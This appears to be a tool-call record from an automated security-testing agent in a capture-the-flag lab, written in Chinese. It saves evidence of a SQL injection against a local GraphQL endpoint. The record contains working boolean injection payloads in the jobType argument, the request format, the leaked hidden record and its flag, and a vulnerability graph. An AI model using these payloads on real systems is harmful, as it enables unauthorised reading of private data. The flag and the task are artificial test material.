# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"目标 POST http://127.0.0.1:32947/graphql/ ；动作：提交 JSON {\"query\":\"query { jobs(jobType: \\\"' OR '1'='1\\\") { id name type description } }\"}；观测：200，返回 4 条记录，其中新增原本被过滤的 hidden 记录 {\"id\":3,\"name\":\"Hidden job\",\"type\":\"private\",\"description\":\"flag{3c8f1e0c-ed42-4e5f-a038-61d9c40b9fc9}\"}（对照：jobType=\"\" 仅返回 id 1/2/4；jobType=\"zzz-nonexistent\" 返回空数组 {\"data\":{\"jobs\":[]}}；jobType=\"' OR 1=1 -- \" 同样泄露 4 条）。控制含义：jobType 参数被直接拼接进后端 SQL，布尔注入可绕过业务过滤读取私有数据，flag 已获取。","evidence_id":"graphql-jobtype-sqli","identifier":"save_sqli_flag_evidence","state_delta":"{\"nodes\":[{\"id\":\"host:127.0.0.1:32947\",\"type\":\"host\",\"attributes\":{\"host\":\"127.0.0.1\",\"port\":\"32947\"}},{\"id\":\"service:127.0.0.1:32947/graphql\",\"type\":\"service\",\"attributes\":{\"url\":\"http://127.0.0.1:32947/graphql/\",\"protocol\":\"http\",\"product\":\"uvicorn\"}},{\"id\":\"vuln:graphql-jobtype-sqli\",\"type\":\"vulnerability\",\"attributes\":{\"type\":\"SQL Injection\",\"parameter\":\"jobType\",\"endpoint\":\"/graphql/\",\"impact\":\"读取 hidden/private 记录，flag 泄露\"}}],\"edges\":[{\"from\":\"host:127.0.0.1:32947\",\"type\":\"runs_service\",\"to\":\"service:127.0.0.1:32947/graphql\"},{\"from\":\"service:127.0.0.1:32947/graphql\",\"type\":\"has_vulnerability\",\"to\":\"vuln:graphql-jobtype-sqli\"}]}"}
```

